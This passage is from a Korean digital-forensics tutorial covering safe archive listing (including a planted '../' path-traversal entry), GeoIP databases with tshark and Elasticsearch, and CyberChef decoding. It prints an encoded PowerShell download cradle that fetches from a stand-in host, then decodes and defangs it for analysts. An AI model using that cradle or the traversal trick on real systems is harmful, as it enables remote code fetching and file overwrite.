7z l -slt slip.zip | grep '^Path = ' | grep -E '^Path = (/|.*\.\./)'
```

- 첫 `grep`: `Path = `로 시작하는 줄(항목 이름)만 남깁니다.
- 둘째 `grep -E`: 이름이 `/`로 시작하거나(절대 경로) `../`를 포함하는 줄만 남겨요.

**(직접 실행 결과)**

```text
Path = ../../tmp_a4_planted.txt
```

한 개가 걸렸습니다. 이 파일을 `s1/a/b` 폴더 안에서 풀어 보면:

**(직접 실행 결과)** `unzip` 6.00

```text
 extracting: report.txt
warning:  skipped "../" path component(s) in ../../tmp_a4_planted.txt
 extracting: tmp_a4_planted.txt
```

`unzip`은 경고를 내고 `../`를 떼어 **폴더 안에** 풀었습니다. 7-Zip 23.01도 `../`를 떼고 폴더 안에 풀었는데, 이쪽은 **경고 없이** "Everything is Ok"만 찍었어요. 요즘 주요 도구는 이렇게 막아 주지만, 그렇다고 목록 확인을 건너뛰면 안 됩니다. 이유는 두 가지예요. 첫째, 분석 스크립트나 오래된 도구가 같은 보호를 한다는 보장이 없습니다. 둘째, 도구가 **이름을 조용히 바꿔서** 풀었다는 사실을 결과 폴더만 보고는 모를 수 있어요. 보고서에 "압축 안 항목 이름은 `../../tmp_a4_planted.txt`였다"고 쓰려면 목록을 먼저 봐야 합니다. 그래서 규칙은 **목록 → 새 빈 폴더 → 일반 사용자 권한으로 풀기**예요. 증거 폴더 안이나 관리자 권한으로 풀지 않습니다.

## 5. GeoIP: IP에 위치 붙이기 { #geoip }

### 5.1 GeoIP 데이터베이스란 { #geoip-what }

**GeoIP 데이터베이스**는 IP 주소 범위마다 **추정 위치**(나라, 지역, 도시, 위도·경도, 정확도 반경)를 붙여 둔 표예요. 같은 방식으로 주소 범위마다 **자율 시스템 번호(ASN, Autonomous System Number)**&#8203;와 그 조직 이름을 붙인 ASN 데이터베이스도 있습니다. 많이 쓰는 것은 MaxMind의 무료판(GeoLite)과 유료판(GeoIP)이고, 파일 형식은 `.mmdb`(MaxMind DB)예요. Wireshark, Zeek, Elasticsearch, Arkime가 모두 이 형식을 읽습니다.

비유하면 **전화번호의 지역번호**예요. 02로 시작하면 서울이라고 짐작하죠. 비유가 안 맞는 곳이 바로 이 도구를 조심해야 하는 이유입니다. 휴대전화나 인터넷 전화처럼 번호와 실제 위치가 다를 수 있듯이, IP도 **VPN, 클라우드, CDN, 이동통신사의 대규모 NAT** 뒤에서는 실제 사용자가 아니라 **그 장비가 있는 곳**(또는 등록된 곳)을 가리켜요. 그리고 지역번호표는 거의 안 바뀌지만, IP 주소의 주인과 위치는 **계속 바뀝니다.**

### 5.2 준비: 계정, 라이선스 키, geoipupdate { #geoip-setup }

MaxMind의 무료판도 **계정과 라이선스 키**가 있어야 내려받을 수 있습니다. 내려받기와 갱신은 `geoipupdate`라는 공식 도구가 해요. 설정 파일(`GeoIP.conf`)은 이런 모양입니다.

```text
AccountID 000000
LicenseKey 발급받은_라이선스_키
EditionIDs GeoLite2-ASN GeoLite2-City GeoLite2-Country
DatabaseDirectory /var/lib/GeoIP
```

- `AccountID`, `LicenseKey`: 계정 번호와 키. 키를 설정 파일에 적어 두기 싫다면 `GEOIPUPDATE_LICENSE_KEY_FILE` 환경 변수로 **키가 든 파일의 경로**를 줄 수도 있어요.
- `EditionIDs`: 받을 데이터베이스 이름을 빈칸으로 나열합니다.
- `DatabaseDirectory`: 저장할 폴더. 실행할 때 `-d`로 바꿀 수도 있어요.

```bash
geoipupdate -v -f /etc/GeoIP.conf
```

- `-v`: 무엇을 하는지 자세히 찍습니다. `-f`: 설정 파일 위치.

MaxMind 문서의 예시는 이 명령을 cron으로 **일주일에 두 번** 돌립니다. 그런데 포렌식 쪽에서 더 중요한 습관은 따로 있어요. 데이터베이스가 계속 바뀌니까, **결과에 데이터베이스의 판(빌드 시각)을 함께 적는 것**입니다. 석 달 뒤 같은 IP를 다시 조회하면 다른 나라가 나올 수 있거든요. 판은 `mmdblookup --verbose`로 볼 수 있어요(5.3절). 옛 판을 보관해 두면 좋겠지만, 무료판 약관은 **새 판이 나온 뒤 30일 안에 옛 판을 지우도록** 하고 있으니(2026-12-09 확인, 약관은 바뀔 수 있어요) 판 정보를 기록하는 쪽이 현실적입니다.

### 5.3 연습용 데이터베이스로 직접 해 보기 { #practice-mmdb }

이 시리즈의 예제 주소(`203.0.113.0/24` 같은 문서용 주소)는 실제 데이터베이스에 위치가 없어요. 그래서 **문서용 범위만 담은 연습용 `.mmdb`**&#8203;를 파이썬 `mmdb-writer` 패키지로 직접 만들었습니다. 나라 이름은 지어냈고, 나라 코드는 국제 표준(ISO 3166-1)이 **사용자 지정용으로 남겨 둔** `XA`, `XB`, `XC`를 썼어요.

```python
from mmdb_writer import MMDBWriter
from netaddr import IPSet

w = MMDBWriter(ip_version=6, ipv4_compatible=True,
               database_type='GeoLite2-City', languages=['en'],
               description={'en': 'practice DB for documentation ranges (not real geolocation)'})
w.insert_network(IPSet(['203.0.113.0/25']),
    {'country': {'iso_code': 'XA', 'names': {'en': 'Exampleland'}},
     'city': {'names': {'en': 'Port Sample'}},
     'location': {'latitude': -33.0, 'longitude': 151.0, 'accuracy_radius': 100}})
w.insert_network(IPSet(['203.0.113.128/25']),
    {'country': {'iso_code': 'XB', 'names': {'en': 'Testonia'}}})
w.insert_network(IPSet(['198.51.100.0/24']),
    {'country': {'iso_code': 'XC', 'names': {'en': 'Docuvia'}}})
w.to_db_file('Practice-City.mmdb')
```

- `database_type='GeoLite2-City'`: 파일 안의 "종류" 표시입니다. Wireshark와 Elasticsearch는 이 값을 보고 도시 데이터베이스로 다뤄요. 진짜 MaxMind 자료라는 뜻은 아닙니다.
- `insert_network(범위, 값)`: 주소 범위 하나에 위치 정보를 붙입니다. 값의 구조(`country.iso_code`, `city.names.en`, `location.accuracy_radius`)는 실제 도시 데이터베이스와 같은 모양으로 맞췄어요.

조회는 `mmdblookup`으로 합니다.

```bash
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 country names en
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 location
mmdblookup --file Practice-City.mmdb --ip 10.10.6.14 country names en
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 --verbose
```

- `--file`, `--ip`: 데이터베이스와 찾을 주소. 뒤에 붙인 `country names en`은 값 안에서 따라갈 **경로**예요.
- `--verbose`: 데이터베이스의 메타데이터(판 정보)도 함께 찍습니다.

**(직접 실행 결과)** (줄임)

```text
  "Exampleland" <utf8_string>
  {
    "latitude": -33.000000 <double>
    "longitude": 151.000000 <double>
    "accuracy_radius": 100 <uint16>
  }
  Could not find an entry for this IP address (10.10.6.14)
  Database metadata
    Build epoch:   1796824638 (2026-12-09 13:57:18 UTC)
    Type:          GeoLite2-City
```

사설 주소 `10.10.6.14`는 **항목이 없다**고 나옵니다. 사설 주소는 어디에나 있으니 위치가 있을 수 없죠. `accuracy_radius` 100은 "이 좌표에서 **반경 100km 안**쯤"이라는 뜻이에요. 좌표가 소수점까지 찍혀 나와도 그만큼 정밀하다는 뜻이 아닙니다. `Build epoch`가 5.2절에서 말한 판 정보예요.

### 5.4 tshark와 Wireshark에 연결하기 { #geoip-wireshark }

Wireshark는 설정의 *Name Resolution → MaxMind database directories*에 `.mmdb`가 든 **폴더**를 등록하면 IP마다 위치 필드를 붙여 줍니다. tshark에서는 같은 설정을 한 번만 바꿔 실행할 수 있어요.

```bash
tshark -o 'uat:maxmind_db_paths:"/tmp/a4/geo"' -r extra.pcap \
  -Y 'ip.geoip.dst_country' -T fields -e ip.dst -e ip.geoip.dst_country -e ip.geoip.dst_city \
  | sort | uniq -c
```

- `-o 'uat:maxmind_db_paths:"폴더"'`: Wireshark가 표(UAT, User Accessible Table) 형식으로 저장하는 설정 `maxmind_db_paths`를 이번 실행에서만 이 폴더로 바꿉니다. 파일이 아니라 **폴더**를 줘요.
- `-Y 'ip.geoip.dst_country'`: 목적지 나라 정보가 붙은 패킷만 남깁니다.
- `-e ip.geoip.dst_country -e ip.geoip.dst_city`: 목적지의 나라, 도시 이름 칸.
- `sort | uniq -c`: 같은 줄끼리 묶어 개수를 셉니다.

**(직접 실행 결과)**

```text
      8 198.51.100.140	Docuvia	
     82 203.0.113.80	Exampleland	Port Sample
```

방향을 가리지 않는 필드도 있어요. 같은 파일에서 세어 보면:

| 디스플레이 필터 | 패킷 수 |
| --- | --- |
| `ip.geoip.src_country == "Exampleland"` | 41 |
| `ip.geoip.dst_country == "Exampleland"` | 82 |
| `ip.geoip.country == "Exampleland"` | 123 |

`ip.geoip.country`는 출발지든 목적지든 **한쪽이라도** 맞으면 걸립니다(41 + 82 = 123). 그리고 `-o` 없이, 즉 데이터베이스 없이 `-Y 'ip.geoip.dst_country'`로 세면 **0**이 나왔어요. 필터 문법은 맞으니 오류도 없습니다. 또 하나의 조용한 실패죠. GeoIP 필드로 0이 나오면 데이터베이스가 연결돼 있는지부터 확인하세요.

### 5.5 Elasticsearch에 연결하기 { #geoip-elasticsearch }

Elasticsearch의 수집 파이프라인(2.13강)에는 `geoip` 처리기가 있어요. 기본으로는 MaxMind의 무료 도시·나라·ASN 데이터베이스를 **스스로 내려받아** 씁니다. 그럼 인터넷이 막힌 분석 환경(증거를 다루는 곳은 대개 그래요)에서는 어떻게 될까요?

```bash
curl -s -XPUT localhost:9200/_ingest/pipeline/geo-default -H 'Content-Type: application/json' -d '
{"processors":[{"geoip":{"field":"destination.ip","target_field":"destination.geo"}}]}'

curl -s -XPOST 'localhost:9200/_ingest/pipeline/geo-default/_simulate?filter_path=docs.doc._source' \
  -H 'Content-Type: application/json' -d '
{"docs":[{"_source":{"destination":{"ip":"203.0.113.80"}}}]}'
```

- 첫 명령: `destination.ip` 칸을 조회해 결과를 `destination.geo`에 넣는 파이프라인을 만듭니다.
- 둘째 명령 `_simulate`: 문서를 실제로 저장하지 않고 파이프라인을 **시험 삼아** 통과시켜요. `filter_path`로 결과의 `_source`만 남겼습니다.

**(직접 실행 결과)**

```text
{"docs":[{"doc":{"_source":{"destination":{"ip":"203.0.113.80"},"tags":["_geoip_database_unavailable_GeoLite2-City.mmdb"]}}}]}
```

위치 칸 대신 **태그**가 붙었습니다. 데이터베이스를 내려받지 못했다는 표시예요(`_ingest/geoip/stats`에서도 내려받기 실패 1건이 보였습니다). 문서는 오류 없이 저장되니, 이 태그를 찾아보지 않으면 "위치 정보가 없는 주소들"로 오해하기 쉬워요.

인터넷 없이 쓰려면 `.mmdb` 파일을 각 노드의 설정 폴더 아래 `ingest-geoip` 폴더에 넣고, 처리기에 `database_file`로 이름을 줍니다. 연습용 데이터베이스로 해 볼게요.

```bash
docker exec es mkdir -p /usr/share/elasticsearch/config/ingest-geoip
docker cp Practice-City.mmdb es:/usr/share/elasticsearch/config/ingest-geoip/Practice-City.mmdb

curl -s -XPUT localhost:9200/_ingest/pipeline/geo-practice -H 'Content-Type: application/json' -d '
{"processors":[{"geoip":{"field":"destination.ip","target_field":"destination.geo",
                         "database_file":"Practice-City.mmdb"}}]}'
```

- `docker exec … mkdir`, `docker cp`: 컨테이너 안의 설정 폴더(`/usr/share/elasticsearch/config`) 아래에 `ingest-geoip`를 만들고 파일을 넣습니다. 컨테이너가 아니라면 설치 폴더의 `config/ingest-geoip`에 넣으면 돼요.
- `"database_file":"Practice-City.mmdb"`: 기본 데이터베이스 대신 이 파일을 씁니다.

세 주소를 시험해 보면:

**(직접 실행 결과)** (보기 좋게 줄바꿈)

```text
{"destination":{"geo":{"country_name":"Exampleland","city_name":"Port Sample",
                       "location":{"lat":-33.0,"lon":151.0},"country_iso_code":"XA"},
                "ip":"203.0.113.80"}}
{"destination":{"geo":{"country_name":"Docuvia","country_iso_code":"XC"},"ip":"198.51.100.140"}}
{"destination":{"ip":"10.10.6.14"}}
```

두 가지를 봐 두세요. 사설 주소에는 **위치 칸도 태그도 붙지 않았어요.** "데이터베이스에 없음"은 오류가 아니니까요. 그리고 기본으로 붙는 칸에는 **정확도 반경이 없습니다.** 처리기에 `"properties":["country_iso_code","city_name","location","accuracy_radius"]`를 주자 `"accuracy_radius":100`이 함께 붙었어요. 지도에 점을 찍을 거라면 이 값을 꼭 같이 남기세요. 점 하나가 실제로는 반경 100km의 원이라는 걸 잊지 않게요.

### 5.6 위치 정보를 해석할 때 { #geoip-interpretation }

**(가상 사례)** 위협 정보 팀의 IP 하나를 조회했더니 "Exampleland, Port Sample"이 나왔습니다. 보고서에 "공격자는 Exampleland에 있다"고 써도 될까요?

- ① 관찰한 사실: **이 판(빌드 시각)의 이 데이터베이스는** 그 주소 범위를 Exampleland의 Port Sample 근처(반경 100km)로 **추정**한다.
- ② 가설: 그 주소를 쓰는 장비가 그 지역에 있다. 그 장비를 공격자가 직접 쓰는지, 빌린 서버인지, VPN 출구인지는 아직 모른다.
- ③ 추가 증거가 필요한 결론: "공격자가 어디에 있다"는 말은 위치 데이터베이스만으로는 할 수 없어요. ASN 데이터베이스로 **어떤 조직의 망인지**(호스팅 업체, 이동통신사, 가정용 인터넷)부터 보고, 같은 주소를 쓴 다른 활동, 외부 기관의 정보 같은 다른 증거가 필요합니다.

그래도 GeoIP는 쓸모가 많아요. "평소에 한 번도 연결하지 않던 나라로 갑자기 많은 데이터가 나갔다" 같은 **기준선(baseline)과의 차이**를 찾을 때, 수만 개의 주소를 나라나 ASN으로 묶어 **훑어볼 때** 특히 그렇습니다. 결론의 근거가 아니라 **어디를 먼저 볼지 정하는 도구**로 쓰세요.

## 6. CyberChef: 인코딩 겹을 하나씩 벗기기 { #cyberchef }

### 6.1 CyberChef란 { #cyberchef-what }

**CyberChef**는 영국 정부 기관(GCHQ)이 공개한 웹 기반 도구로, 인코딩, 압축, 암호화, 형식 변환 같은 수백 가지 **작업(operation)**&#8203;을 끌어다 순서대로 쌓아 **레시피(recipe)**&#8203;를 만들고, 입력을 그 레시피에 통과시킵니다. 2.14강에서 PowerShell의 `-EncodedCommand`를 `base64`와 `iconv`로 풀었는데, 같은 일을 클릭 몇 번으로 하면서 **각 단계의 결과를 바로 눈으로 확인**할 수 있다는 게 장점이에요.

비유하면 **요리 레시피**입니다. "물에 불리기 → 껍질 벗기기 → 데치기"처럼 순서가 중요하고, 같은 재료라도 순서를 바꾸면 결과가 달라져요. 비유가 안 맞는 곳: 요리는 망치면 버려야 하지만, CyberChef는 단계를 끄고 켜고 순서를 바꿔 가며 **몇 번이고 다시** 해 볼 수 있습니다. 그래서 무엇으로 인코딩됐는지 모를 때 시행착오에 좋아요.

### 6.2 자주 쓰는 레시피 세 가지 { #cyberchef-recipes }

아래는 레시피의 **구성 방법**입니다. 결과는 같은 일을 하는 명령줄 도구로 확인했어요.

**① PowerShell의 인코딩된 명령: `From Base64` → `Decode text`(UTF-16LE (1200))**

PowerShell의 `-EncodedCommand`는 명령을 **UTF-16LE**로 바꾼 뒤 Base64로 인코딩합니다. 그래서 Base64만 풀면 글자 사이에 널 바이트가 끼어 있어요. 이런 문자열은 `A`가 유난히 자주 보이는 게 특징입니다(널 바이트가 Base64에서 `A`로 많이 나타나요).

```text
KABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAHUAcABkAGEAdABlAC0AYwBoAGUAYwBrAC4AZQB4AGEAbQBwAGwAZQAuAG8AcgBnAC8AcAAnACkA
```

```bash
base64 -d enc1.txt | iconv -f UTF-16LE -t UTF-8
```

**(직접 실행 결과)**

```text
(New-Object Net.WebClient).DownloadString('http://update-check.example.org/p')
```

`iconv`를 빼고 Base64만 풀면 `(\0N\0e\0w\0…`처럼 글자 사이에 `\0`(널)이 보여요. CyberChef에서 `From Base64`만 넣었을 때 글자 사이에 점이나 빈칸 같은 게 끼어 보이면, `Decode text`를 더하고 인코딩을 `UTF-16LE (1200)`으로 고르면 됩니다.

**② 압축 후 Base64: `From Base64` → `Gunzip`**

스크립트 안에 큰 덩어리를 숨길 때는 gzip으로 압축한 뒤 Base64로 인코딩하는 경우가 많아요. 이런 문자열은 **`H4sI`로 시작**하는 게 특징입니다. gzip의 첫 바이트 `1f 8b 08`이 Base64로 `H4sI`가 되거든요.

```text
H4sIAAAAAAAAAwXBqxKAIBQFwF+xIQHoVs0YDGYeZwBFYJjr4Oe7O2sMsdsLjiYNkifsmhMKcbnVUXI1/qCeSphZJGqLUm/zhiBchLslPvO0DFl7UI3xH3SGDwROAAAA
```

```bash
base64 -d enc2.txt | gunzip
```

**(직접 실행 결과)**

```text
(New-Object Net.WebClient).DownloadString('http://update-check.example.org/p')
```

**③ 보고서에 넣기 전에: `Defang URL`, `Defang IP Addresses`**

보고서나 메신저에 악성 주소를 그대로 붙이면 누군가 실수로 누르거나, 도구가 자동으로 링크를 만들어 버려요. 그래서 `http`를 `hxxp`로, `.`을 `[.]`로 바꿔 **누를 수 없게(defang)** 만듭니다. CyberChef에는 이 일을 하는 작업이 따로 있어요. 명령줄에서 비슷하게 하면:

```bash
echo 'http://update-check.example.org/p' | sed -e 's/^http/hxxp/' -e 's/\./[.]/g'
```

**(직접 실행 결과)**

```text
hxxp://update-check[.]example[.]org/p
```

!!! tip "Magic 작업은 '추천'까지만"
    CyberChef의 `Magic` 작업은 입력을 보고 **어떤 작업이 맞을지 추측해서** 제안합니다. 처음 보는 문자열의 실마리를 찾는 데 좋지만, 추측이니 그 결과를 그대로 보고서에 쓰지 말고, 제안된 작업으로 레시피를 직접 만들어 **각 단계를 확인**하세요.

### 6.3 민감한 자료를 넣을 때 { #cyberchef-privacy }

CyberChef의 공식 설명에 따르면 **모든 처리는 브라우저 안에서** 이뤄지고, 입력과 레시피는 CyberChef 웹 서버로 보내지지 않아요. 그래도 사건 자료를 다룰 때는 두 가지를 지킵니다.

- **내려받은 사본을 쓰기.** CyberChef는 전체를 내려받아 인터넷 없이 실행할 수 있어요. 분석용 격리 환경에 사본을 두면 "외부 사이트에 증거를 붙여 넣었다"는 질문 자체를 피할 수 있습니다.
- **링크 공유를 조심하기.** CyberChef의 주소(URL)에는 레시피와 **입력까지** 담을 수 있어서, 동료에게 레시피를 보내려고 주소를 복사하면 증거 내용까지 함께 갈 수 있어요. 레시피만 보내고 싶다면 입력을 비운 뒤 복사하거나, 레시피를 따로 저장해서 보내세요.

## 7. 실제 조사에서는 이렇게 씁니다 { #in-practice }

1. **받은 그대로 해시**를 먼저 남깁니다. 압축 파일은 받은 파일의 해시와 풀린 내용의 해시를 구분해 적어요(2.3절).
2. 로그는 `zgrep`과 `zcat -f`로 다루고, **파일별 첫 줄·끝 줄 시각 표**로 증거 기간과 빈틈을 기록합니다(2.3절).
3. 반복문은 `for f in *.pcap`과 `"$f"`로, 많은 파일은 `find -print0 | xargs -0`으로 돌리고, **합계를 원본과 맞춰** 봅니다(3.1~3.2절).
4. 세션 단위 작업(본문 꺼내기, 스트림 따라가기)은 **합친 pcap**에서 합니다(3.3절).
5. 압축 파일은 **목록 → 새 빈 폴더 → 일반 권한으로 풀기 → 해시**. 목록에서 `../`와 절대 경로를 거릅니다(4절).
6. GeoIP 결과에는 **데이터베이스 판**과 **정확도 반경**을 함께 적고, 위치는 결론이 아니라 우선순위를 정하는 데 씁니다(5절).
7. 인코딩은 CyberChef(내려받은 사본)나 명령줄로 풀고, 보고서에 넣는 주소는 defang 합니다(6절).
8. 결과를 적을 때마다 **"무엇을, 몇 개 보고 나온 숫자인지"**&#8203;를 붙입니다. 0건이라면 특히요.

## 8. 2026년 기준 보충 { #updates-2026 }

- **[보충] GeoLite는 계정과 키가 필요하고, 옛 판은 지워야 한다** (확인: 2026-12-09). MaxMind의 무료 데이터베이스는 계정과 라이선스 키로 내려받고, 무료판 약관은 새 판이 나온 뒤 30일 안에 옛 판을 지우도록 합니다. MaxMind는 IP 위치가 **본질적으로 부정확**하며 정확도 반경이 몇 km에서 1,000km까지라고 설명해요. [MaxMind: GeoLite](https://dev.maxmind.com/geoip/geolite2-free-geolocation-data), [MaxMind: 데이터베이스 갱신](https://dev.maxmind.com/geoip/updating-databases).
- **[보충] Elasticsearch의 GeoIP 데이터베이스는 저절로 바뀌고, 오래 끊기면 만료된다** (확인: 2026-12-09). 기본으로 3일마다(`ingest.geoip.downloader.poll.interval`) 새 판을 확인하고, 30일 동안 연결하지 못하면 데이터베이스가 만료되어 문서에 `_geoip_expired_database` 태그가 붙어요. 처음부터 받지 못했다면 5.5절처럼 `_geoip_database_unavailable_…` 태그가 붙는 것을 직접 확인했습니다. 같은 데이터베이스를 쓰는 `ip_location` 처리기도 있습니다. [Elastic: GeoIP processor](https://www.elastic.co/docs/reference/enrich-processor/geoip-processor).
- **[주의] 같은 로그라도 수집한 날에 따라 위치가 다를 수 있다.** 위 두 항목 때문에, 수집 시점에 붙인 위치와 나중에 다시 조회한 위치가 다를 수 있어요. 수집 파이프라인에서 붙인 위치는 **그때의 판**으로 붙은 것이라는 점을 보고서에 적으세요.
- **[보충] CyberChef 주소에는 입력이 담길 수 있다** (확인: 2026-12-09). 공식 설명은 처리가 브라우저 안에서만 이뤄진다고 하면서, 주소를 복사하면 레시피와 입력을 함께 공유할 수 있다고 안내합니다. [CyberChef README](https://github.com/gchq/CyberChef).
- **[보충] Wireshark는 2.6부터 MaxMind의 `.mmdb` 형식을 쓴다** (확인: 2026-12-09). 그 이전 판은 옛 GeoIP 형식을 썼으니, 오래된 안내 글의 설정 이름(*GeoIP database directories*)은 지금 판과 다릅니다. [Wireshark Wiki: HowToUseGeoIP](https://wiki.wireshark.org/HowToUseGeoIP).

## 9. 정리 { #summary }

- 압축된 로그는 `grep`이 아니라 `zgrep`으로 찾고, 이어 읽을 때는 `zcat -f`를 쓰며, 파일 순서는 이름이 아니라 **시간**으로 정합니다. 파일별 첫 줄·끝 줄 시각 표가 증거 기간을 보여 줘요.
- `$(ls …)` 반복문은 빈칸에서 이름을 자릅니다. 와일드카드와 따옴표, 또는 `find -print0 | xargs -0`을 쓰고, 합계를 원본과 맞춰 봅니다.
- 시간으로 쪼갠 pcap은 세션을 자릅니다. 본문 꺼내기 같은 세션 단위 작업은 `mergecap`으로 합친 뒤에 해요.
- 압축 파일은 풀기 전에 `7z l -slt`로 목록부터 봅니다. ZIP은 목록이 평문이고, AES ZIP은 `unzip`이 못 풀며, 7z 머리글 암호화는 이름까지 숨깁니다. `../`와 절대 경로를 거르세요.
- GeoIP는 추정 위치입니다. 데이터베이스 판과 정확도 반경을 함께 적고, 결론이 아니라 우선순위를 정하는 데 씁니다. 데이터베이스가 없으면 tshark는 0을, Elasticsearch는 태그를 냅니다.
- CyberChef는 레시피로 인코딩 겹을 하나씩 벗기는 도구입니다. 내려받은 사본을 쓰고, 공유 주소에 입력이 담기지 않게 조심하세요.

## 복습 문제 { #review }

**문제 1. (조용한 실패)** 신입 분석가가 `grep -c beacon /var/log/squid/access.log*`의 결과가 모두 0이라며 "지난 2주 동안 그 주소로의 요청은 없었다"고 보고했습니다. 무엇을 먼저 확인하겠습니까?

??? success "정답과 해설"
    파일 목록에 `.gz`(또는 `.xz`, `.bz2`) 파일이 있는지 확인합니다. `grep`은 압축된 바이트를 그대로 읽으니 압축 파일 안의 글자를 찾지 못하고, 오류 없이 0을 냅니다. `zgrep`(형식에 맞는 도구)으로 다시 찾아야 해요. 그리고 2주라는 기간이 실제로 파일에 들어 있는지도 봅니다. 회전 설정에 따라 그보다 짧은 기간만 남아 있을 수 있으니, 2.3절처럼 파일별 첫 줄·끝 줄 시각을 확인해 "본 기간"을 정확히 적습니다.

**문제 2. (순서)** 받은 로그 묶음이 메일로 전달되는 과정에서 모든 파일의 수정 시각이 같은 시각으로 바뀌었습니다. 오래된 것부터 이어 읽으려면 어떻게 순서를 정하겠습니까? 가장 확실한 방법은 무엇인가요?

??? success "정답과 해설"
    `ls -tr`은 수정 시각을 보므로 쓸 수 없습니다. 회전 번호를 숫자로 비교하는 `ls -rv`로 큰 번호(오래된 것)부터 정렬할 수 있어요. 가장 확실한 방법은 **파일 안의 첫 줄과 끝 줄 시각**을 직접 확인하는 것입니다(2.3절의 반복문). 이름 규칙이 서버마다 다를 수 있고(날짜를 붙이는 `dateext` 같은 설정), 내용의 시각은 복사로 바뀌지 않으니까요. 이어 읽은 뒤에는 시간이 거꾸로 가는 줄 수를 세어 0인지 확인합니다.

**문제 3. (빈칸)** 다음 반복문의 문제를 두 가지 찾고 고쳐 보세요.

```bash
for f in $(find . -name '*.pcap'); do tshark -r $f -q -z io,stat,0 2>/dev/null; done
```

??? success "정답과 해설"
    ① `$(find …)`의 출력은 빈칸과 줄바꿈에서 잘리므로 이름에 빈칸이 있는 파일이 여러 낱말로 나뉩니다. ② `$f`에 따옴표가 없어서 반복문 안에서 또 잘립니다. 게다가 `2>/dev/null`이 "파일 없음" 오류를 버려 실패가 보이지 않아요. 고친 모양은 예를 들어 `find . -name '*.pcap' -print0 | xargs -0 -n1 sh -c 'echo "== $1"; tshark -r "$1" -q -z io,stat,0' _`입니다. 출력마다 파일 이름을 찍게 했고, 처음에는 `2>/dev/null`을 빼서 오류를 봅니다.

**문제 4. (세션)** 시간 단위로 쪼갠 pcap 24개에서 특정 호스트와의 TCP 스트림 하나를 따라가야 합니다. 24개를 모두 합치기엔 너무 큽니다. 어떻게 하겠습니까?

??? success "정답과 해설"
    먼저 그 스트림이 걸친 시간대를 찾습니다(플로우 기록이나 파일별 집계로). 그 시간대의 파일과 **앞뒤 경계 파일**만 골라, 각각에서 BPF로 그 호스트(필요하면 포트까지)만 걸러 작은 파일을 만든 뒤(`tcpdump -r 입력 -w 출력 'host 10.10.6.14 and port 80'`) `mergecap`으로 합쳐요. 그다음 합친 파일에서 스트림을 따라가거나 본문을 꺼냅니다. 파일마다 따로 따라가면 3.3절처럼 세션이 잘려 조각만 나옵니다.

**문제 5. (압축)** 단말 팀이 보낸 `evidence.zip`을 `unzip -P infected`로 풀려니 `need PK compat. v5.1 (can do v4.6)`이 나옵니다. 동료가 "암호가 틀렸나 보다"라고 합니다. 맞나요? 어떻게 하겠습니까?

??? success "정답과 해설"
    아닙니다. 이 메시지는 압축 파일이 `unzip`이 지원하지 않는 방식(대개 AES 암호화)으로 만들어졌다는 뜻이에요. `7z l -slt evidence.zip`으로 `Method`를 확인하면 `AES-256` 같은 값이 보일 것이고, `7z x -pinfected -o새폴더 evidence.zip`으로 풀면 됩니다. 풀기 전에 목록에서 `../`나 절대 경로가 없는지 확인하고, 푼 파일의 해시를 기록하세요.

**문제 6. (해석)** 네트워크에서 카빙한 ZIP의 목록에 `customer_list_2026.xlsx`, 크기 1,204,331바이트, `Method = ZipCrypto Deflate`가 보입니다. 암호는 모릅니다. 보고서에 무엇을 쓸 수 있고, 무엇을 쓸 수 없나요?

??? success "정답과 해설"
    **쓸 수 있는 것:** 그 시각에 그 크기의 ZIP이 전송됐고, 목록상 그 이름과 원래 크기를 가진 항목이 들어 있었으며, ZipCrypto로 암호화돼 있었다는 것(CRC 값도 기록할 수 있어요). **쓸 수 없는 것:** 그 파일의 실제 내용이 고객 명단이었다는 것. 항목 이름은 만든 사람이 마음대로 붙일 수 있습니다. 내용을 말하려면 단말의 원본 파일(같은 이름, 같은 크기, CRC 비교)이나 암호가 필요해요. 참고로 ZipCrypto는 알려진 평문 공격이 가능한 약한 방식이라, 법적 절차와 승인이 있다면 내용을 복구할 길이 있을 수 있다는 점도 적어 둘 수 있습니다.

**문제 7. (GeoIP)** Kibana 대시보드의 지도에서 의심 연결이 한 도시 위에 정확히 점으로 찍혀 있습니다. 관리자가 "공격자 위치를 찾았다"고 말합니다. 어떻게 설명하겠습니까?

??? success "정답과 해설"
    그 점은 **그 판의 데이터베이스가 그 주소 범위를 그 근처로 추정한 것**이에요. 정확도 반경이 수십~수백 km일 수 있고(기본 처리기 설정에는 이 값이 빠져 있으니 `accuracy_radius`를 함께 남기세요), VPN, 클라우드, 호스팅 업체의 주소라면 공격자가 아니라 그 서버의 위치입니다. 또 데이터베이스는 계속 갱신되므로 수집 시점에 붙은 위치가 지금과 다를 수 있어요. ASN으로 어떤 조직의 망인지 확인하고, 다른 증거와 함께 봐야 위치에 대해 말할 수 있습니다.

**문제 8. (데이터베이스 없음)** tshark로 `ip.geoip.country == "Exampleland"`를 걸었더니 0이 나왔고, Elasticsearch에서는 같은 주소의 문서에 `geo` 칸이 없습니다. 두 결과 모두 "그 나라와의 통신은 없다"는 뜻일까요? 각각 무엇을 확인하겠습니까?

??? success "정답과 해설"
    아닐 수 있습니다. tshark는 MaxMind 데이터베이스 폴더가 설정돼 있지 않으면 GeoIP 필드가 아예 생기지 않아 0을 냅니다. Wireshark의 *MaxMind database directories* 설정이나 `-o 'uat:maxmind_db_paths:"폴더"'`를 확인하고, 데이터베이스가 연결된 상태에서 아무 패킷에나 `ip.geoip.country`가 붙는지 봅니다. Elasticsearch에서는 문서의 `tags`에 `_geoip_database_unavailable_…`나 `_geoip_expired_database`가 있는지 확인합니다. 태그가 없고 `geo`도 없다면 데이터베이스에 그 주소가 없는 경우(사설 주소 등)예요.

**문제 9. (CyberChef)** 동료가 CyberChef에서 수상한 PowerShell 명령을 풀고, 그 화면의 주소를 복사해 외부 협력사 담당자에게 메일로 보냈습니다. 무엇이 문제일 수 있나요?

??? success "정답과 해설"
